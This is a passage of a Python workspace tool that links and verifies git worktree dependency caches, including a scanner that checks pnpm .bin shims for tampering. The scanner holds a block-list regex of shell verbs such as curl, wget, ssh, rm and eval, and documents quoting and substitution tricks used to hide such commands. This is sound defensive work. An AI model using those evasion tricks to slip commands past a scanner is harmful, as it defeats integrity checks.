#!/usr/bin/env python3
"""wt-link — worktree private dependency views + legacy cache linking.

The private model is the default: a worktree owns its node_modules and
target (no shared cache symlinks), every pnpm-lock.yaml root installs
privately, and `verify --private` refuses any old shared view.

Legacy shared farms remain reachable only through an explicit
``--legacy-link`` flag on `worktree` / `sweep`. The post-checkout hook no
longer links anything automatically.

Single Python implementation replacing the bash `_hooks/post-checkout`
linking half + `_tools/wt-sweep.sh`, per the 2026-09-15 user directive
(workspace tooling is Python unless there is a compelling reason).

Modes
  sweep [--legacy-link] [--log PATH] [--refresh-fingerprint]
                      default: READ-ONLY fleet report listing legacy cache
                      symlinks and pnpm lock-root counts; no links written.
                      --legacy-link: apply old shared-farm linking and verify
                      every two-segment worktree (mutex, fingerprint and
                      rc-4 behaviour unchanged for that opt-in path).
  worktree <path> [--legacy-link]
                      default: no-op with a skip line (hook entrypoint, exit
                      0). --legacy-link: link ONE legacy shared-farm worktree
                      (mutex; lock contention exits 4, W2-7).
  verify <path> --private [--require-real-node-modules]
                      private-model gate: refuse any node_modules symlink at
                      any depth, any target or target/*/deps symlink. With
                      --require-real-node-modules, every pnpm-lock.yaml root
                      must have a real node_modules directory. Lock-free and
                      read-only; used by wt_new after private installs.
  verify <path> [--strict]
                      legacy shared-farm verification, plus drift checks. (a)
                      fingerprint (W2-6): the lockfile hashes recorded in
                      the worktree's .wt-link-fingerprint.json at link time
                      are compared against the main checkout's current
                      pnpm-lock.yaml / Cargo.lock. A mismatch prints a
                      FINGERPRINT-DRIFT warning (stderr) and does NOT
                      change the exit code — the point is to make "the
                      shared farm was re-installed since this worktree was
                      linked" visible before gates run (L52). (b)
                      installed-version identity: every symlinked
                      @celestia-island/* package's package.json version is
                      compared with the version the WORKTREE's own
                      pnpm-lock.yaml resolves; a mismatch is VERSION-DRIFT
                      on stderr and also does not change the exit code,
                      because a branch bump that has not been re-installed
                      yet is a legitimate intermediate state (easy-hydro
                      #190 R4: the verified 0.55.540 had been replaced by
                      the main checkout's 0.55.539 and the gates went green
                      on a state that lasted until the next install).
                      `--strict` upgrades VERSION-DRIFT to a refusal. (c)
                      cross-tree links: every worktree-local
                      @celestia-island/* symlink is realpath'd and checked
                      against <main>/node_modules/.pnpm/; a link resolving
                      there is CROSS-TREE-LINK — pnpm verify-deps-before-run
                      rewrote it, so the worktree's gates run on the main
                      checkout's farm and the answer stops being about this
                      worktree (erp #404 R2). VERSION-DRIFT cannot see this
                      when both sides name the same version, which is why it
                      is a check of its own; `--strict` upgrades it too.
                      A REAL root node_modules is not a failure: it is
                      IN-PLACE-INSTALL (arona #612 / erp #404 really installed
                      to run their gates on a version the shared farm lacked),
                      a warning that never changes the exit code, not even
                      under --strict. Its .pnpm is deliberately not inspected.
                      A worktree whose own copy of a dead directory is a real
                      install is reported, not refused, for that dead farm.
                      (d) the MAIN checkout's own dependency links
                      (2026-12-12): verify used to stop at the hop it owns and
                      print OK while every link inside the main checkout's
                      node_modules resolved nowhere (an install inside a
                      symlinked worktree had rewritten the shared farm, and
                      the worktree's removal left it dangling: easy-hydro-erp
                      2026-12-04, shittim-chest 2026-12-12). A node_modules in
                      which EVERY link dangles is a dead farm: refused
                      outright. A live node_modules with some dangling links
                      warns (DANGLING-DEP-LINK; ``--strict`` refuses), and a
                      link that really resolves under a worktree root is
                      WRITTEN-THROUGH-LINK, likewise a warning that
                      ``--strict`` upgrades. A raw-target scan of every MAIN
                      package-level node_modules link (farm_check's depth /
                      prune walk) catches the live write-through whose
                      realpath folds through the worktree's node_modules link
                      back into the main store: WRITTEN-THROUGH-DEEP, likewise
                      a warning that ``--strict`` upgrades. Only ``verify`` reports these:
                      a manual call; the legacy ``sweep`` verifies its own
                      link farm.
  selftest            offline assertions on a throwaway fixture (367; the
                      version-identity cases stand in for easy-hydro #190
                      R4 — symlinked manifest 0.55.539 against the worktree's
                      own lockfile 0.55.540 — and pin both rc lanes:
                      warn-by-default, refuse under --strict. The cross-tree,
                      in-place and consistent lanes pin the three states
                      verify now distinguishes).

Install mutex (W2-7, L52 lesson: a concurrent install/link-npm-siblings
once rewrote the shared main-checkout node_modules farm and gates
silently tested unlocked dependency versions): every legacy write mode
(worktree / sweep with --legacy-link) takes a non-blocking flock on
/mnt/work/runner-shared/.wt-link-<repo>.lock before touching anything.
Contended → error + rc 4 (sweep finishes the uncontended repos first,
then exits 4). verify stays read-only on links and lock-free, except the
L87 exclude backfill: it may append one line to the repo's local
<common-gitdir>/info/exclude (unlocked — worst case a duplicate line).

Fingerprint policy (legacy): `worktree --legacy-link` records
.wt-link-fingerprint.json when it creates links or when none exists yet
(creation-time baseline, never silently refreshed — refreshing would mask
the very drift we want to see). Legacy `sweep` never writes fingerprints
into other agents' worktrees
by default; pass --refresh-fingerprint to (re)record for every verified
worktree as a deliberate operator action.

Rules mirrored from the original bash hook:
  - only /mnt/work/codespace/_worktree/<repo>/<slug> (exactly one slash);
  - MAIN derived from `git rev-parse --git-common-dir`, must be
    /mnt/work/codespace/<repo>/.git (independent clones are no-ops);
  - node_modules: depth <= 3 under MAIN (dirs and symlinks), never
    descending into node_modules/.git/target;
  - target/*/deps → readonly cache links only, never the whole target/;
  - self-referential node_modules in MAIN → skip with an error line;
  - an existing entry at the destination is left untouched (a real dir
    where a link is expected is reported as a warning).

Everything reports a reason. Nothing is silent.
"""

from __future__ import annotations
import argparse
import fcntl
import hashlib
import io
import json
import os
import re
import stat as _stat
import subprocess
import sys
import tempfile
import time
from contextlib import redirect_stdout, redirect_stderr
from pathlib import Path

PREFIX = "/mnt/work/codespace/_worktree/"
MAIN_ROOT = "/mnt/work/codespace/"
# /mnt/codespace is a bind mount of /mnt/work/codespace (2026-10-20 storage
# migration): manual CLI calls arrive spelled via the alias just as often as
# via the canonical path, so classify accepts both (verify_links already
# compares via device+inode for exactly this reason).
WORKTREE_PREFIXES = (PREFIX, "/mnt/codespace/_worktree/")
# /mnt/_worktree/<repo>/<slug> → 5 separators
WORKTREE_SEPS = PREFIX.rstrip(os.sep).count(os.sep) + 2
LOCK_DIR = "/mnt/work/runner-shared"
FINGERPRINT_NAME = ".wt-link-fingerprint.json"
FINGERPRINT_LOCKFILES = ("pnpm-lock.yaml", "Cargo.lock")
RC_LOCK_BUSY = 4

def run_git(args: list[str], cwd: str) -> str | None:
    try:
        out = subprocess.run(
            ["git", *args], cwd=cwd, capture_output=True, text=True, timeout=30
        )
    except (OSError, subprocess.TimeoutExpired):
        return None
    return out.stdout.strip() if out.returncode == 0 else None


def classify_worktree(path: str) -> tuple[str | None, str]:
    """Return (main_checkout, reason). main_checkout None = skip."""
    if not os.path.isdir(path):
        return None, "not a directory"
    shape_ok = False
    for prefix in WORKTREE_PREFIXES:
        rel = os.path.relpath(path, prefix)
        if not rel.startswith("..") and rel.count(os.sep) == 1:
            shape_ok = True
            break
    if not shape_ok:
        return None, "path shape not <repo>/<slug>"
    gitcd = run_git(["rev-parse", "--git-common-dir"], path)
    if gitcd is None:
        return None, "not a git worktree (rev-parse failed)"
    # MAIN_ROOT's bind alias (/mnt/codespace) is accepted too: wt_new.py
    # registers worktrees under the canonical spelling since 2026-11-09, and
    # git string-compares the forward pointer against exactly that spelling.
    main_roots = (MAIN_ROOT, "/mnt/codespace/")
    if gitcd.endswith("/.git") and gitcd.startswith(main_roots):
        main = gitcd[: -len("/.git")]
        if os.path.isdir(os.path.join(main, ".git")):
            return main, "ok"
        return None, f"no main checkout at {main}"
    return None, f"common dir {gitcd} is not a workspace main .git (expected under {MAIN_ROOT} or its bind alias)"


def _parent_is_tracked(main: str, parent: str) -> bool:
    """Is *parent* a directory git knows — the root, or one with tracked files?

    A ``node_modules`` under a directory the tree does not track at all is an
    orphan left by an old install (akivili's ``packages/npm/`` carried nothing
    but a real node_modules for weeks). Linking it into a worktree creates an
    untracked directory the worktree's ``git status`` reports as noise, and
    a cache nobody resolves against. Skip it: a tracked parent is what makes a
    node_modules a cache of THIS repository.
    """
    if os.path.abspath(parent) == os.path.abspath(main):
        return True
    rel = os.path.relpath(parent, main)
    listed = run_git(["ls-files", "--", rel], main)
    if listed is None:
        # git did not answer (not: it answered "nothing tracked"). Treat that as
        # tracked so a broken git never silently shrinks the source set; the
        # link count in `verify` then reports the oddity instead of hiding it.
        print(f"⚠️ wt-link: git ls-files failed for {rel!r} under {main} — treating its node_modules as a source", file = sys.stderr)
        return True
    return bool(listed)


def scan_sources(main: str) -> list[str]:
    """node_modules at any depth (no internal descent, tracked parent) + target/*/deps.

    Depth is bounded by the walk pruning ``.git`` / ``target`` / ``node_modules``
    at every level, not by a counter: a package four levels deep
    (``packages/a/b/webui/node_modules``) is as much a cache of this repository
    as a root one. An earlier ``depth <= 3`` in this docstring described a guard
    that had no effect — the loop's last statement could not stop the next
    iteration — and is gone with the statement.
    """
    sources: list[str] = []
    for root, dirs, _files in os.walk(main):
        if "node_modules" in dirs and _parent_is_tracked(main, root):
            sources.append(os.path.join(root, "node_modules"))
        dirs[:] = [d for d in dirs if d not in (".git", "target", "node_modules")]
    target_dir = os.path.join(main, "target")
    if os.path.isdir(target_dir):
        for entry in sorted(os.scandir(target_dir), key=lambda e: e.name):
            deps = os.path.join(target_dir, entry.name, "deps")
            if entry.is_dir() and os.path.isdir(deps):
                sources.append(deps)
    return sources


def main_pathologies(main: str) -> list[str]:
    """L98 (2026-11-04): a cache source in MAIN must be a real directory.

    A node_modules that is a *symlink* in MAIN is always a disease — at best
    a machine-specific absolute path (shun #150 tracked one into the tree),
    at worst self-referential/dangling, which leaves pnpm unable to even
    create the directory while everything downstream "sees" it exist.
    apply_links only warns-and-skips, so a diseased MAIN used to sail
    through verify; this check fails loud instead (fail-closed discipline).

    Own scan, not scan_sources: os.walk sorts dangling links into *files*,
    so the shared scanner never even sees the worst case (ELOOP isdir=False).
    """
    problems: list[str] = []
    main_depth = main.rstrip(os.sep).count(os.sep)
    for root, dirs, files in os.walk(main):
        depth = root.rstrip(os.sep).count(os.sep) - main_depth
        for name in ("node_modules",):
            if name in dirs or name in files:
                p = os.path.join(root, name)
                if not os.path.islink(p):
                    continue
                target = os.readlink(p)
                if os.path.abspath(target) == p:
                    kind = "self-referential"
                elif os.path.isabs(target):
                    kind = "absolute"
                else:
                    kind = "relative"
                problems.append(
                    f"MAIN-DISEASE {os.path.relpath(p, main)}: cache source is a "
                    f"symlink ({kind} -> {target}); untrack it (git rm --cached) "
                    f"and install a real directory in MAIN"
                )
        dirs[:] = [d for d in dirs if d not in (".git", "target", "node_modules")]
        if depth > 3:
            dirs[:] = []
    return problems


def shim_integrity(main: str) -> list[str]:
    """Every ``node_modules/.bin/*`` in MAIN must still be the shim it says it is.

    Three times in one day the shared ``.bin/vitest`` was replaced wholesale:
    an exercise wrote a shim that re-exec'd a ``vitest.real`` beside it and
    deleted a probe file on the way, a later install overwrote it, and a
    hard-link copy was written through to the same inode. Each left a file
    that runs and prints something, so nothing failed loud, and every
    worktree that links the farm inherited it.

    The generator writes one authoritative line at the end of a shim,
    ``# cmd-shim-target=<path>``: the entry the shim was built to exec. So the
    check is a reconciliation, not a guess at what shell looks like. Every
    ``exec`` line must resolve, by real path, to that entry, and the entry must
    sit in the pnpm store, which is the only place the generator links from.
    That holds for a real shim with its interpreter branches, and it catches a
    re-exec beside the shim, an exec of some other existing file, an absolute
    path, a target outside the store, and a forged target line alike. On top of
    that, the body before the target line may not run anything the generator
    never writes: a delete, a download, an interpreter, a chmod, an install.

    What is read: a file whose first two bytes are ``#!`` and whose interpreter
    token, resolved the way the kernel resolves a path, has ``sh`` as its
    basename -- a doubled slash, a dot segment, a parent segment, a relative
    climb, optional whitespace and a NUL cut all resolve to that -- or a file
    that starts with ``#!`` and names ``$basedir``. Anything else under ``.bin`` is
    not a package shim and is not read as shell, so a symlink to a native
    binary (the way pnpm links esbuild) and a script whose kernel interpreter
    resolves to something else (``#!/usr/bin/env node``, ``#!/bin/bash``) are left alone.
    """
    # A reading that carries this marker could not be reduced within the
    # walk bounds; the caller refuses the line rather than guess (the
    # bounds used to return the UNRESOLVED body, which read as clean:
    # rv400 c3-seam S1, sixteen empty forms before a default hid the rm).
    _UNREADABLE = chr(0)
    problems: list[str] = []
    main_depth = main.rstrip(os.sep).count(os.sep)
    def _package_name(path: str) -> str | None:
        """The package a path places under a node_modules directory, scope included.

        Used to compare two spellings when they disagree: the same package
        reached through another tree is stale bookkeeping, a different package
        is a shim pointed at bytes it does not belong to.
        """
        parts = os.path.normpath(path).replace(os.sep, "/").split("/")
        marks = [i for i, part in enumerate(parts) if part == "node_modules"]
        if not marks:
            return None
        i = marks[-1]
        if i + 1 >= len(parts):
            return None
        if parts[i + 1].startswith("@") and i + 2 < len(parts):
            return parts[i + 1] + "/" + parts[i + 2]
        return parts[i + 1]


    def _rel_in_package(path: str) -> str | None:
        """The path inside the package a node_modules path names, scope skipped.

        A store path is anchored at its .pnpm entry, so a package nested inside
        another copy of itself keeps the nested part and is not read as that
        copy's own file.
        """
        parts = os.path.normpath(path).replace(os.sep, "/").split("/")
        marks = [i for i, part in enumerate(parts) if part == "node_modules"]
        if not marks:
            return None
        i = marks[-1]
        store = [k for k in range(1, len(parts)) if parts[k] == ".pnpm" and parts[k - 1] == "node_modules"]
        if store and store[0] + 2 < len(parts) and parts[store[0] + 2] == "node_modules":
            i = store[0] + 2
        j = i + 1
        j += 2 if j < len(parts) and parts[j].startswith("@") else 1
        return "/".join(parts[j:])

    def _store_shaped(path: str) -> bool:
        """True when the path spells a pnpm store but is not one pnpm wrote.

        A path is refused here when any `.pnpm` segment on it sits in a farm
        that carries no install record -- a look-alike tree pnpm never wrote.
        A `.pnpm` segment in a farm that does carry one is accepted: pnpm's
        own truncation of long dependency names can leave a directory whose
        name cannot be parsed back, and the entry tests that follow judge it.
        """
        parts = os.path.normpath(path).replace(os.sep, "/").split("/")
        if ".pnpm" not in parts:
            return False
        return _store_package(path) is None


    def _same_package_entry(got: str, want: str, judged: bool) -> bool:
        """Whether an exec lands where the target line says it should.

        With a record to compare against, that means the same package and the same
        path inside it. Without one -- the target line is data, not a record -- the
        exec is still held to landing in some store entry pnpm wrote: a generated
        shim execs its own package, never a file beside it.
        """
        got_real = os.path.realpath(got)
        if not judged:
            return _store_package(got_real) is not None
        name = _package_name(want)
        return (name is not None
                and _store_package(got_real) == name
                and _package_name(got_real) == name
                and _rel_in_package(got_real) == _rel_in_package(want))


    def _resolve_entry(raw: str, here: str) -> str:
        # The path token of a well-shaped exec line, with the generator's
        # directory variables substituted and the result made absolute.
        for name in ("$basedir_abs", "$basedir_win", "$basedir"):
            raw = raw.replace(name, here)
        if not raw.startswith(os.sep):
            raw = os.path.join(here, raw)
        return os.path.normpath(raw)

    def _word_text(line: str, empty_alternate: bool = False) -> str:
        """The line as sh spells its words: backslashes and quote characters gone.

        A backslash inside a word is a quoting character, not a character of the
        word: sh reads r backslash m as rm and e backslash x e c as exec, and
        quotes do the same, so e quote x quote ec is exec too. The scans read
        this text to decide whether the line carries an exec or a verb, and the
        shape test still reads the original, because a shim that spells its own
        words with quotes does not look like what the generator writes.
        """
        out: list[str] = []
        i = 0
        while i < len(line):
            ch = line[i]
            if ch == chr(92) and i + 1 < len(line):
                out.append(line[i + 1])
                i += 2
                continue
            if ch == chr(39) or ch == chr(34):
                i += 1
                continue
            out.append(ch)
            i += 1
        text = "".join(out)

        # Resolve brace forms one at a time, finding each by BALANCED braces so
        # two forms on one line are read as two (a greedy match glued
        # x${IFS}rm${IFS}-f into one form and swallowed the rm). Inner forms
        # inside a body are resolved first, so a nested ${y} in a default
        # value is EMPTY (concatenated: r${y}m is rm). A PLAIN reference at
        # top level is a word BOUNDARY, not nothing: IFS expands to
        # whitespace (exec${IFS}sh is two words, exec and sh; x${IFS}rm is x
        # then rm), and any reference may be empty, so the words either side
        # stand alone. Dropping it glued execsh together and hid the exec
        # (rv400 S1). A form that can be empty is read both ways: with
        # empty_alternate on it is dropped and the word after it stands alone.
        def _first_brace(s: str):
            i = s.find("${")
            if i < 0:
                return None
            depth = 0
            j = i
            while j < len(s):
                if s.startswith("${", j):
                    depth += 1
                    j += 2
                    continue
                if s[j] == "}":
                    depth -= 1
                    if depth == 0:
                        return (i, j + 1)
                j += 1
            return None

        def _fold_bare(s: str, boundary: bool) -> str:
            '''A bare $name reference.

            EMPTY when boundary is off: it is concatenated into the word, so
            r${y}m and ${x:-${y:-$z}rm} are rm. A word BOUNDARY when on: the
            reference may expand to whitespace (IFS) or to nothing, so a
            top-level reference is read BOTH ways by the caller.
            '''
            s = re.sub(r"\$[A-Za-z_][A-Za-z0-9_]*", " " if boundary else "", s)
            return re.sub(r"\$[@0-9*!#?\\$-]", " " if boundary else "", s)

        _value_re = re.compile(r"^([^:}]*)(:?)([-+=])(.*)$", re.S)
        # Resolve one brace form and recurse into its body; every reference
        # INSIDE a value is EMPTY (concatenated), whatever its nesting.
        def _resolve_body(body: str, ea: bool, depth: int = 0) -> list[str]:
            # A form resolves to ONE reading (its default value) or TWO (a plain
            # reference may be whitespace or nothing); the caller fans them out.
            # Depth is bounded and a too-deep body is UNREADABLE, never the
            # unresolved text: without a cap a ~950-deep default nesting
            # recursed until the interpreter gave up and verify crashed
            # (rv400 fin2-seam S2); returning the body read as clean.
            if depth > 32:
                return [_UNREADABLE]
            variants = [body]
            for _ in range(8):
                done = True
                nxt: list[str] = []
                for t in variants:
                    fr2 = _first_brace(t)
                    if fr2 is None:
                        nxt.append(t)
                        continue
                    done = False
                    a, b = fr2
                    for inner in _resolve_body(t[a + 2 : b - 1], ea, depth + 1):
                        nxt.append(t[:a] + inner + t[b:])
                variants = nxt
                if done:
                    break
            out: list[str] = []
            for t in variants:
                # A word operator (${x#word}, ${x%word}, ${x##}, ${x%%}) runs any
                # substitution inside its word and yields the value, so the word
                # is kept as a reading of its own (rv400 fin2-adv S1).
                q = re.match(r"^([^:#%}]*)([:#%]{1,2})(.*)$", t, re.S)
                if q is not None and q.group(2)[0] in "#%":
                    # A word operator runs any substitution inside its word. The
                    # generator never nests one there, so a word that carries a
                    # substitution or a reference is refused rather than read.
                    w = q.group(3)
                    if "$" in w or chr(96) in w:
                        out.append(_UNREADABLE)
                    else:
                        out.append(_fold_bare(w, False))
                    continue
                q = _value_re.match(t)
                if q is None:
                    out.extend([" ", ""])  # a plain reference: whitespace or nothing
                    continue
                keeps = q.group(2) == ":" and q.group(3) in "-="
                out.append(_fold_bare(q.group(4), False) if (not ea or keeps) else " ")
            return out

        # A top-level plain reference has TWO readings: whitespace (IFS) and
        # nothing (an unset name). Both are produced and both are scanned, so
        # exec${IFS}sh reads as exec + sh and r${y}m as rm. A single reading
        # always loses one of them (rv400 fin-adv S1).
        # A substitution — $(...) or `...` — RUNS its content, and its output
        # may be empty: r$(true)m is rm when true prints nothing, and the content
        # itself runs. Both readings are produced: the content kept, and the form
        # dropped. Padding the content with spaces instead read r true m and hid
        # both the verb and the exec (rv400 c3-mut S1).
        _tick = re.compile(r"`([^`]*)`")
        _cmdsub = re.compile(r"\$\(([^()]*)\)")
        _seeds = [text]
        # Each substitution on the line is independently kept or dropped: the
        # fleet carries at most two per line (measured), so four readings cover
        # every combination, and two stacked ones can no longer concatenate a
        # verb only when BOTH are kept (rv400 fin2-adv S1: $(echo r)$(echo m)).
        for _pat in (_tick, _cmdsub):
            _hits = list(_pat.finditer(text))
            for _mask in range(1 << min(len(_hits), 2)):
                _out = []
                _pos = 0
                for _k, _mm in enumerate(_hits[:2]):
                    _out.append(text[_pos:_mm.start()])
                    _out.append(" " + _mm.group(1) + " " if (_mask >> _k) & 1 else "")
                    _pos = _mm.end()
                _out.append(text[_pos:])
                _seeds.append("".join(_out))
        # THE FLEET BOUNDARY, measured per line over every shim in the workspace
        # (10,138 substitutions, 10,949 backtick pairs, 2,218 shims): at most two
        # backticks (one pair), two command substitutions, one brace form. A line
        # past it is not a generator line; refused rather than read.
        if (text.count(chr(96)) > 2 or text.count("$(") > 2
                or len(re.findall(r"\$\{", text)) > 1):
            return [_UNREADABLE]
        # Two substitutions back to back — same kind or mixed — concatenate their
        # OUTPUTS into one word, and the output of a substitution is anything: no
        # per-pattern mask ever keeps one of each. The fleet nests its two and
        # never stacks them.
        if (")$(" in text or chr(96) + chr(96) in text
                or ("$(" in text and chr(96) in text)):
            return [_UNREADABLE]
        # A substitution never touches a word character either (measured: 0 of
        # 10,138 and 0 of 10,949 in the fleet are word-glued). Its output is
        # anything, so $(echo ex)ec, r$(echo m) and `echo r`m spell a word no
        # reading can name.
        def _word_glued(m_):
            a_, b_ = m_.start(), m_.end()
            if b_ < len(text) and text[b_] == chr(34):
                b_ += 1
            if a_ > 0 and text[a_ - 1] == chr(34):
                a_ -= 1
            before = text[a_ - 1] if a_ > 0 else ""
            after = text[b_] if b_ < len(text) else ""
            return bool(re.match(r"\w", before)) or bool(re.match(r"\w", after))

        if any(_word_glued(m_) for m_ in re.finditer(r"\$\([^()]*\)|`[^`]*`", text)):
            return [_UNREADABLE]

        _variants = list(_seeds)
        for _round in range(16):
            progressed = False
            nxt = []
            for t in _variants:
                fr = _first_brace(t)
                if fr is None:
                    nxt.append(t)
                    continue
                progressed = True
                i, j = fr
                for body in _resolve_body(t[i + 2 : j - 1], empty_alternate):
                    nxt.append(t[:i] + body + t[j:])
            _variants = nxt
            if not progressed:
                break
        else:
            # sixteen rounds and still reducing: the line is beyond the walk
            _variants = [_UNREADABLE]
        # A bare top-level reference has the same two readings as a braced one
        # (whitespace, or nothing): both are produced, so exec$IFS sh reads as
        # exec + sh and r$y m as rm. The braced forms already fanned out inside
        # _resolve_body; this is the unbraced half.
        out = []
        for t in _variants:
            out.append(_fold_bare(t, True))
            out.append(_fold_bare(t, False))
        return out


    def _store_package(path: str) -> str | None:
        """The package a store directory holds, read from its own name.

        A real store entry is `.pnpm/<name>@<version>.../node_modules/<name>`:
        the directory and the package under it agree, and the farm around the
        entry carries pnpm's own install record. A scoped name is written
        `@babel+core@7.29.13` in the directory and `@babel/core` under it, so
        the plus is read as a slash. A directory without a version is not a
        store entry, neither is a hoisted `.pnpm/node_modules/<name>`, and
        neither is a look-alike tree that pnpm never wrote into. None when the
        path is not under a store at all.
        """
        parts = os.path.normpath(path).replace(os.sep, "/").split("/")
        marks = [k for k in range(1, len(parts)) if parts[k] == ".pnpm" and parts[k - 1] == "node_modules"]
        if not marks:
            return None
        i = marks[0]
        if not (os.path.isfile(os.sep.join(parts[:i + 1] + ["lock.yaml"]))
                or os.path.isfile(os.sep.join(parts[:i] + [".modules.yaml"]))):
            return None
        if i + 3 >= len(parts) or parts[i + 2] != "node_modules":
            return None
        held = parts[i + 3]
        if held.startswith("@") and i + 4 < len(parts):
            held = held + "/" + parts[i + 4]
        dirname = parts[i + 1]
        name = ("@" + dirname[1:].split("@", 1)[0]) if dirname.startswith("@") else dirname.split("@", 1)[0]
        h = held.replace("/", "+")
        if held != name.replace("+", "/"):
            # pnpm cuts a dep path it must hash to 87 characters and appends a
            # 32-character lowercase hex hash, so the directory can spell only the
            # head of the package name: accept it when the shape is exactly that
            # and the head is a prefix of the name under node_modules, case kept
            if not (len(dirname) == 120 and re.fullmatch(r"_[0-9a-f]{32}", dirname[87:])
                    and h.startswith(dirname[:87])):
                return None
            return held
        bare = dirname[1:] if dirname.startswith("@") else dirname
        _, at, rest = bare.partition("@")
        m = re.match(r"([^@_]*)(.*)", rest)
        version, after = m.group(1), m.group(2)
        # the cut can land right at the at sign: a 120-char name with a hex tail
        if (not version and len(dirname) == 120 and re.fullmatch(r"_[0-9a-f]{32}", dirname[87:])
                and dirname[:87] == name + "@"):
            return held
        # the version runs up to the peer suffix, and an at sign right after it
        # is a forged name, not a version
        return held if at and version and not after.startswith("@") else None

    # Comment lines are not special-cased. Deciding where sh stops reading a
    # line means tracking words through escapes, quotes, brace and command
    # substitution nesting, and every approximation of it that was tried here
    # left a shape where the check skipped a line sh runs. Reading every line
    # instead costs nothing on real shims: of 28490 whole-line comments and
    # 1178 lines carrying a hash across the 2166 of them measured when this was written (every main checkout and worktree then present), none naming a verb
    # or an exec.
    def _same_bytes(a: str, b: str) -> bool:
        """Whether two paths name the same file on disk, whatever symlinks spell them.

        A real farm reaches one package through several spellings (the .pnpm path, the
        hoisted node_modules link, the workspace-level link). Comparing the strings or
        their real paths calls those different files; comparing the inode does not.
        """
        try:
            return os.path.samefile(a, b)
        except OSError:
            return False
    NL = chr(10)
    target_re = re.compile(r"^# cmd-shim-target=(.*)$", re.M)
    plain_path = re.compile(r"[-+./0-9@_A-Za-z]+")

    # A verb is a finding wherever it appears as a word: at the start, after
    # whitespace or a separator, after a bracket, an assignment or a redirect,
    # or right after a quote (sh -c 'rm ...'). It may be given by path (/bin/rm).
    # The exec line is held to the whitelist above; everything ELSE in the body
    # is read here, and the generator writes none of these words as a command,
    # so there is no shape to exempt. install and source are matched as the bare
    # word only, so a store path segment named source or install is not a verb.
    _Q = chr(34) + chr(39) + chr(96) + chr(92) * 2
    _lead = r"(?:^|[\s;|&()=>" + _Q + r"])"
    _tail = r"(?![\w-])"
    never = re.compile(_lead + r"(?:[^\s;|&()" + _Q + r"]*/)?(rm|mv|cp|ln|curl|wget|eval|python3?|perl|chmod|chown|tee|unlink|dd|sudo|trap|kill|env|nohup|xargs|npx|npm|pnpm|yarn|timeout|watch|ssh|scp|make|cargo|script|docker|podman|kubectl|systemctl|crontab|alias|unalias|builtin|whereis|xdg-open)" + _tail)
    never_bare = re.compile(_lead + r"(install|source)" + _tail)
    dot_source = re.compile(_lead + r"(\.)(?=[\s;|&()]+[^\s;|&()])")
    # Any shell word on a body line runs a script: with an argument it runs the
    # file the argument names, with none it reads one from stdin (cat x | sh).
    # The generator never writes one on a body line, so there is no operand
    # shape to judge: the word is the finding.
    shell_run = re.compile(_lead + r"((?:[^\s;|&()" + _Q + r"]*/)?(?:ba|da)?sh)" + _tail)
    # The ONE prose in the fleet that names a shell word: pnpm own comment about
    # the bash macOS ships as sh (two phrasings across pnpm versions). Matched
    # as the exact line, not as a shape a command line can borrow.
    _pnpm_bash_note = re.compile(
        r"^[ " + chr(9) + r"]*#[ " + chr(9) + r"]*(?:The bash [0-9.]+ that macOS ships as sh answers \x60command -p -v\x60 from PATH\.|\x60command -p -v\x60 cannot tell, because the bash [0-9.]+ that macOS ships as sh|answers it from PATH\.)[ " + chr(9) + r"]*$")

    def _verb_hit(code: str, line_is_pnpm_bash_note: bool):
        if line_is_pnpm_bash_note:
            return None
        return never.search(code) or never_bare.search(code) or dot_source.search(code) or shell_run.search(code)

    for root, dirs, files in os.walk(main):
        depth = root.rstrip(os.sep).count(os.sep) - main_depth
        here_bin = os.path.basename(root) == ".bin"
        under_modules = os.path.basename(os.path.dirname(root)) == "node_modules"
        if here_bin and under_modules:
            for name in sorted(files):
                shim = os.path.join(root, name)
                if os.path.islink(shim) and not os.path.exists(shim):
                    continue
                # Regular files only, and checked BEFORE the first read: opening a
                # FIFO under .bin would block that read forever, and verify runs
                # inside wt_new, where a stuck check is worse than a missed one.
                try:
                    if not _stat.S_ISREG(os.stat(shim).st_mode):
                        continue
                except OSError:
                    continue
                try:
                    head = open(shim, encoding="utf-8", errors="replace", newline="").read(2)
                except OSError:
                    continue
                if head != "#!":
                    continue
                try:
                    text = open(shim, encoding="utf-8", errors="replace", newline="").read()
                except OSError:
                    continue
                first = text.split(NL, 1)[0]
                toks = first[2:].split()
                interp = os.path.normpath(toks[0].split(chr(0), 1)[0]) if toks else ""
                if not (os.path.basename(interp) == "sh" or "$basedir" in text):
                    continue
                rel = os.path.relpath(shim, main)
                if chr(0) in text:
                    # sh drops a NUL from a word, so the halves either side read as
                    # one: an exec or a verb can be spelt across it. No shim the
                    # generator writes carries one.
                    problems.append("SHIM-INTEGRITY " + rel + ": the file carries a NUL byte; sh drops it and reads the words either side as one")
                    continue
                target = target_re.search(text)
                if target is None:
                    problems.append("SHIM-INTEGRITY " + rel + ": a shell file under .bin with no cmd-shim-target line; a generated shim carries one, so this file was written by hand or replaced")
                    continue
                if not text.rstrip().endswith(target.group(0).rstrip(chr(13))):
                    problems.append("SHIM-INTEGRITY " + rel + ": the cmd-shim-target line is not its last line; something was appended after generation")
                declared = target.group(1).strip()
                if not declared.startswith(os.sep):
                    declared = os.path.join(root, declared)
                want = os.path.normpath(declared)
                want_real = os.path.realpath(want)
                # The declared entry is the package path (node_modules/<pkg>/...) in a
                # real shim: it reaches the store through a symlink, so the check is on
                # the real path, not on the spelling. A target whose real path is gone,
                # or lands in another worktree, names bytes this farm does not hold.
                # The store test is on the real path: a real shim names the package path
                # (node_modules/<pkg>/...) and reaches the store through a symlink. A
                # target whose root has vanished is stale bookkeeping, not a replaced
                # shim: the line records where the generator linked from, and a reclaimed
                # worktree leaves it behind while the shim keeps running on its exec line.
                # Only a shim that cannot run at all is refused, and the exec check below
                # decides that.
                if os.path.exists(want_real) and os.sep + ".pnpm" + os.sep not in want_real + os.sep:
                    problems.append("SHIM-INTEGRITY " + rel + ": its cmd-shim-target line names " + want + ", which resolves to " + want_real + " outside the pnpm store")
                    continue
                # A backslash at the end of a line joins it to the next with
                # nothing in between: sh deletes both, so a word split across the
                # join is one word, and reading the halves as separate words would
                # hide an exec told over two lines.
                joined_parts: list[str] = []
                pending = ""
                for raw in text.split(NL):
                    if pending:
                        raw = pending + raw
                        pending = ""
                    # a line continues only when it ends in an odd run of backslashes: an even run
                    # escapes its own last one and the newline ends the line, as sh reads it
                    run = len(raw) - len(raw.rstrip(chr(92)))
                    if run % 2 == 1:
                        pending = raw[:-1]
                    else:
                        joined_parts.append(raw)
                if pending:
                    joined_parts.append(pending)
                joined = NL.join(joined_parts)
